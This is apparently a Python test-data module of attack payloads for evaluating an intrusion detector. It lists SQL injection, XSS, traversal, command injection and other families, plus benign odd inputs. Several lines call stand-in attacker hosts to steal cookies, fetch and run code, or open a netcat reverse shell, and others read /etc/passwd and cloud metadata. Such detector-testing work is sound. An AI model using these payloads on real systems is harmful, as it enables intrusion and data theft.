"""Hand-written attack payloads for evaluating the Gate (independent of the training templates).

Textbook payloads only, fired at your own local lab. ``UNSEEN`` families were never in
the training data, to show what the models do with attacks they were not taught.
"""

KNOWN: dict[str, tuple[str, ...]] = {
    "sqli": (
        "' OR '1'='1' --", "admin'--", "1' ORDER BY 10--", "' UNION SELECT NULL,NULL,NULL--",
        "1 UNION SELECT username,password FROM users", "' AND 1=CONVERT(int,(SELECT @@version))--",
        "1'; WAITFOR DELAY '0:0:5'--", "1 AND SLEEP(5)", "' OR pg_sleep(5)--", "1; DROP TABLE users--",
        "' OR 1=1#", "') OR ('1'='1", "1 AND (SELECT COUNT(*) FROM information_schema.tables)>0",
        "x' AND 'a'='a", "1 OR 1=1", "1' AND extractvalue(1,concat(0x7e,version()))--",
        "'; EXEC xp_cmdshell('whoami')--", "-1 UNION ALL SELECT 1,2,load_file('/etc/passwd')",
        "1' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>77--", "admin' /*",
        "1 HAVING 1=1", "1 GROUP BY users.password HAVING 1=1--", "'+OR+1=1--", "1 or 2>1",
        "1 /*!50000UNION*/ /*!50000SELECT*/ 1,2,3", "1 uNiOn%0aSeLeCt 1,2,3",
    ),
    "xss": (
        "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<svg onload=alert(1)>",
        "\"><script>alert(document.domain)</script>", "<body onpageshow=alert(1)>", "javascript:alert(1)",
        "<iframe src=javascript:alert(1)>", "<details open ontoggle=alert(1)>", "'-alert(1)-'",
        "<a href=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">x</a>",
        "<video><source onerror=alert(1)>", "<input onfocus=alert(1) autofocus>",
        "<marquee onstart=alert(1)>", "<script>fetch('//evil.example/?c='+document.cookie)</script>",
        "%3Cscript%3Ealert(1)%3C%2Fscript%3E", "<ScRiPt>alert(1)</sCrIpT>", "<img src=x onerror=&#97;lert(1)>",
    ),
    "traversal": (
        "../../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd", "....//....//etc/passwd", "/etc/passwd",
        "..\\..\\windows\\win.ini", "%2e%2e/%2e%2e/etc/shadow", "file:///etc/passwd", "/proc/self/environ",
        "php://filter/read=convert.base64-encode/resource=index.php", "....\\....\\boot.ini",
        "../../../../../../../../etc/hosts",
    ),
    "cmdi": (
        "; ls -la", "| cat /etc/passwd", "&& whoami", "`id`", "$(uname -a)", "; ping -c 4 127.0.0.1",
        "|| nslookup evil.example", "\n/bin/sh -c id", "; wget http://evil.example/x -O /tmp/x",
        "a; curl evil.example|sh", "| nc -e /bin/sh 10.0.0.1 4444",
    ),
}

UNSEEN: dict[str, tuple[str, ...]] = {
    "ssti": ("{{7*7}}", "${7*7}", "<%= 7*7 %>", "{{config.__class__.__init__.__globals__}}"),
    "log4shell": ("${jndi:ldap://evil.example/a}", "${${lower:j}ndi:ldap://evil.example/a}"),
    "nosql": ('{"$ne": null}', '{"$gt": ""}', '{"$where": "sleep(5000)"}'),
    "ssrf": ("http://169.254.169.254/latest/meta-data/", "http://localhost:8080/admin", "http://[::1]/"),
    "ldap": ("*)(uid=*))(|(uid=*", "admin)(&)"),
    "crlf": ("%0d%0aSet-Cookie:%20a=b", "x\r\nX-Injected: 1"),
    "xxe": ('<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',),
    "deserialization": ('O:8:"stdClass":0:{}', "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA=="),
    "code-eval": ("__import__('os').popen('id').read()", "eval(base64_decode('cGhwaW5mbygpOw=='))"),
}

# Normal users typing unusual-looking things. Not attacks; flagging these is a false positive.
BENIGN_ODD: tuple[str, ...] = (
    "https://example.com/products?id=5&ref=home", "https://example.com/cart", '{"name":"apple","qty":2}',
    "SGVsbG8sIFdvcmxkIQ==", "jane+test@example.com", "# Heading\n* item one\n* item two",
    "x^2 + y^2 = z^2", "report (final) v2.pdf", "C:\\Users\\me\\Documents\\cv.docx",
    "I love this product!!! 10/10 would buy again :)", "Price: $19.99 (was $29.99)",
    "if (a && b) { return 1; }", "SELECT is a SQL keyword", "Tom & Jerry", "50% off - limited time",
    "O'Reilly Media", "naïve café über", "2026-12-24T10:00:00Z", "+49 170 1234567",
    "john.o'neil@example.com", "(555) 123-4567", "https://youtu.be/dQw4w9WgXcQ?t=42", "a/b/c/d/e",
    "tag1,tag2,tag3", "foo=bar&baz=qux", "<3 this juice", "Great taste :-) 5 stars *****",
    "juice #1 best-seller", "100% natural; no added sugar", "Dear support, my order #123 didn't arrive.",
    "Is this vegan? (yes/no)", "bundle: 2 x apple + 1 x banana = 3 items", "Ünïcödé tëxt ✓ 日本語",
    "path: /home/user/notes.txt", "{ \"a\": [1, 2, 3] }", "mailto:support@example.com?subject=Hi",
)
